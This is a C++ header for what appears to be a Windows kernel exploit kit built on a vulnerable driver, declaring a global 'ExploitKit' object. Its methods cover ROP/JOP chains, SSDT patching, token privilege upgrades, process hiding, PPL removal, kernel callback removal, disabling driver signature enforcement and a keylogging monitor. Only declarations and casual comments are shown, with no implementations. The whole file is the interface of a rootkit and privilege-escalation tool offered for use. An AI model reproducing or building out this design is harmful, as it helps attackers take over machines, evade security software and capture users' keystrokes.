#pragma once
#include <windows.h>
#include <iostream>
#include <optional>
#include <thread>
#include <process.h>
#include <psapi.h>
#include <fltuser.h> 
#include <stdio.h>

#pragma comment(lib, "psapi.lib")
#pragma comment(lib, "FltLib.lib")
class VulnerableDriver;
#include "VulnerableDriverReadWrite.h"

#include "ntdll.h"
#include "offsets.h"
#include "NtoskrnlStructs.hpp"

// need this silly little struct for callback remval. 2 weeks later and i barely even remember coding this :/ 
struct DriverInfo {
	UINT64 address;
	char name[MAX_PATH];
	UINT64 size;
	UINT64 callbacklocation;
};


//leetcoded a bit so its time for oob
class VulnerableDriver; 

class Kit {
public: //side note public & private is soooo stupid just make everything public
	kerneloffsets offsets;
	VulnerableDriver& driver;
	Kit(VulnerableDriver& drv) : driver(drv), offsets{ 0 } {}

	//online initiliziation (onlineresolve.cpp)
	bool initoffset(char option); 

	 //everything required for a rop chain (rop.cpp)
	HANDLE createdummyThread(void);
	UINT64 tidfinder(DWORD tid);
	UINT64 stackbasefinder(UINT64 ethread);
	UINT64 targetretaddress(UINT64 stackbase, UINT64 ntobase);
	void setuprop();
	void ropreturn(UINT64 ntobase, UINT64 targetret, UINT64 threadhandle);

	//everything relating to eprocess structure (eprocess.cpp) -- these structures are heavily reused across other classes. be careful deleting
	UINT64 admineprocess();
	UINT64 getprocessbypid(UINT64 pid);
	void hideprocessbypid(UINT64 pid);
	void tokenupgrader(UINT64 pid);
	void tokenupgradebyaddr(UINT64 addr);
	void unhidebyaddr(UINT64 addr);
	UINT64 getkrnlbase(const char* targetName);
	void removeppl(UINT64 pid);

	//everything related to remapping SSDT tables (remap.cpp)
	void FreezeProcess(UINT64 pid);
	void UnfreezeProcess(UINT64 pid);
	UINT64 getpteaddr(UINT64 virtualAddress, UINT64 pteBase);
	UINT64 getbase();
	NTSTATUS ExecuteKernelFunction(UINT64 arg1, UINT64 arg2, UINT64 arg3, UINT64 arg4, UINT64 target_function_rva);
	void CloneSSDTPage(UINT64 original_page_va, void* shadow_page);
	void PatchShadowSSDT(UINT64 ntobase, UINT64 kesdtbase, UINT64 entry_virtual_address, UINT64 original_page_va, void* shadow_page, UINT64 target_function_rva, UINT32 sysno);
	void SwapPTE(UINT64 original_pte_addr, UINT64 shadow_pte_addr, UINT64& orig_pte_val);

	//everything related to jop chain (jop.cpp)
	UINT64 deviceObjectFromHandle(HANDLE hDevice);
	void startjop(UINT64 targetEProcess, UINT64 nvBase, UINT64 ntosBase, UINT64 deviceObject, UINT64 ioctlSlotAddr, HANDLE hDevice);
	void setupjop(UINT64 targetEProcess);

	//everything to do with callback removal (callback.cpp)
	void ParseLinkedListCallbacks(UINT64 listHead, const std::vector<DriverInfo>& driverlist);
	void ParseNormalCallbacks(UINT64 callbacklist, const std::vector<DriverInfo>& driverlist);
	void removecallback();

	//driver signing enforcement disable (dse.cpp)
	void DisableDSE();

	//keylogging section (keys.cpp). also the finddriverobjectbyname function can be very useful for later, possibly. 
	UINT64 FindDriverObjectByName(const wchar_t* targetDriverName);
	void RunHardwareDkomMonitor();

	//expiremental section, offset resolution offline (offlineresolve.cpp)
	void ResolveExport(const struct ImageMapping& img, const char* name, UINT64& targetOffset);
	void ResolveInternalPattern(const struct ImageMapping& img, const char* name, const BYTE* sig, const char* mask, UINT64& targetOffset);
	void ResolveWrappedArray(const struct ImageMapping& img, const char* exportName, UINT64& targetOffset);
	void ResolveDirectGlobal(const struct ImageMapping& img, const char* exportName, const char* internalName, UINT64& targetOffset, const BYTE* pattern, const char* mask);
	void ResolveStructOffset(const struct ImageMapping& img, const char* exportName, const char* fieldName, UINT64& targetOffset, int offsetAdjustment = 0);
	void ResolveWrappedStructOffset(const struct ImageMapping& img, const char* exportName, const char* fieldName, UINT64& targetOffset, int offsetAdjustment = 0);
	void ResolveSSDT(const struct ImageMapping& img, UINT64& targetOffset);
	void ResolveDynamicSyscallStub(const struct ImageMapping& img, const char* ntdllName, const char* kernelName, UINT64& targetOffset);
	void ResolveCustomOffset(const struct ImageMapping& img, const char* exportName, const char* fieldName, UINT64& targetOffset, const BYTE* sig, const char* mask, int offsetIndex, int offsetSize, int adjustment = 0);
	void ResolveInternalCustomOffset(const struct ImageMapping& img, const char* fieldName, UINT64& targetOffset, const BYTE* sig, const char* mask, int offsetIndex, int offsetSize, bool isNegative = false, int adjustment = 0);
	void TestPatternScanning(char option);

	UINT64 GetSectionRva(const ImageMapping& img, const char* sectionName);

	//stack frame section
	void FrameEdit();
	void setupFrameEdit(UINT64 scratch, UINT64 stackbase, const char* ipAddress);
};
extern Kit* ExploitKit;


